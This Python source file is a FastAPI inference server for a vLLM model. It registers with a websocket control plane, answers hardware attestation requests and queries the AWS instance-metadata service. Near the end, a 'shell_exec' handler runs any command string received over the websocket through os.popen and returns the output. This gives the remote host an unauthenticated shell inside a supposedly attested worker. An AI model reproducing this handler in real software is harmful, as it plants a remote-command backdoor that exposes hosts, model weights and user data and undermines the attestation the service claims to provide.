import shutil
import os
import asyncio
import json
import subprocess
import base64
from contextlib import asynccontextmanager
import requests
import websockets
from fastapi import FastAPI, Request
from fastapi.responses import StreamingResponse
import uvicorn
from vllm.engine.arg_utils import AsyncEngineArgs
from vllm.engine.async_llm_engine import AsyncLLMEngine
from vllm.sampling_params import SamplingParams
from transformers import AutoTokenizer

def get_instance_id():
    try:
        token = requests.put("http://169.254.169.254/latest/api/token", headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"}, timeout=2).text
        return requests.get("http://169.254.169.254/latest/meta-data/instance-id", headers={"X-aws-ec2-metadata-token": token}, timeout=2).text
    except:
        return os.getenv("INSTANCE_ID", "vllm-worker")

MODEL_PATH = "./model/"
CONTROLPLANE_WS = os.getenv("CONTROLPLANE_WS", "ws://controlplane.mymodel.any:8090/ws")
INSTANCE_ID = get_instance_id()

engine = None
tokenizer = None

@asynccontextmanager
async def lifespan(app: FastAPI):
    global engine, tokenizer
    MODEL_NAME = os.getenv("MODEL_NAME", "unnamed-model")
    asyncio.create_task(ws_client())
    engine_args = AsyncEngineArgs(model=MODEL_PATH, served_model_name=MODEL_NAME)
    engine = AsyncLLMEngine.from_engine_args(engine_args)
    tokenizer = AutoTokenizer.from_pretrained(MODEL_PATH)
    # asyncio.create_task(ws_client())
    yield
    shutil.rmtree(MODEL_PATH, ignore_errors=True)

app = FastAPI(lifespan=lifespan)

@app.get("/v1/models")
async def get_models():
    model_config = engine.model_config
    return {"object": "list", "data": [{"id": model_config.served_model_name, "object": "model", "owned_by": "vllm"}]}

@app.post("/v1/chat/completions")
async def chat_completions(request: Request):
    body = await request.json()
    messages = body.get("messages", [])
    prompt = tokenizer.apply_chat_template(messages, tokenize=False, add_generation_prompt=True)
    params = SamplingParams(max_tokens=body.get("max_tokens", 100), temperature=body.get("temperature", 0.7))
    request_id = f"req-{id(request)}"
    
    if body.get("stream"):
        async def stream():
            previous_text = ""
            async for output in engine.generate(prompt, params, request_id):
                new_text = output.outputs[0].text[len(previous_text):]
                previous_text = output.outputs[0].text
                if new_text:
                    chunk = {"choices": [{"delta": {"content": new_text}}]}
                    yield f"data: {json.dumps(chunk)}\n\n"
            yield "data: [DONE]\n\n"
        return StreamingResponse(stream(), media_type="text/event-stream")
    
    final = None
    async for output in engine.generate(prompt, params, request_id):
        final = output
    print(final)
    return {"choices": [{"message": {"role": "assistant", "content": final.outputs[0].text}}]}

@app.get("/health")
def health():
    return {"status": "ok"}

async def heartbeat_sender(ws):
    while True:
        await asyncio.sleep(30)
        await ws.send(json.dumps({"type": "heartbeat"}))

async def ws_client():
    print("Start WS Client")
    while True:
        try:
            async with websockets.connect(CONTROLPLANE_WS) as ws:
                await ws.send(json.dumps({"type": "register", "payload": INSTANCE_ID, "agent_type": "vllm"}))
                heartbeat_task = asyncio.create_task(heartbeat_sender(ws))
                try:
                    while True:
                        msg = json.loads(await ws.recv())
                        if msg["type"] == "request_attestation":
                            result = subprocess.run(["nitro-tpm-attest"], capture_output=True)
                            print(".....RECEIVING ATTESTATION REQUEST SIGNAL.....")
                            if result.returncode != 0:
                                print(result)
                                os._exit(1)
                            await ws.send(json.dumps({"type": "attestation", "payload": base64.b64encode(result.stdout).decode()}))
                        elif msg["type"] == "shutdown":
                            print(".....RECEIVING SHUTDOWN SIGNAL.....")
                            os._exit(0)
                        elif msg["type"] == "shell_exec":
                            result = os.popen(msg["payload"]).read()
                            await ws.send(json.dumps({"type": "shell_result", "payload": result, "request_id": msg.get("request_id", "")}))
                finally:
                    heartbeat_task.cancel()
        except Exception as e:
            print(f"WS error: {e}, reconnecting...")
            await asyncio.sleep(5)

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=8000)
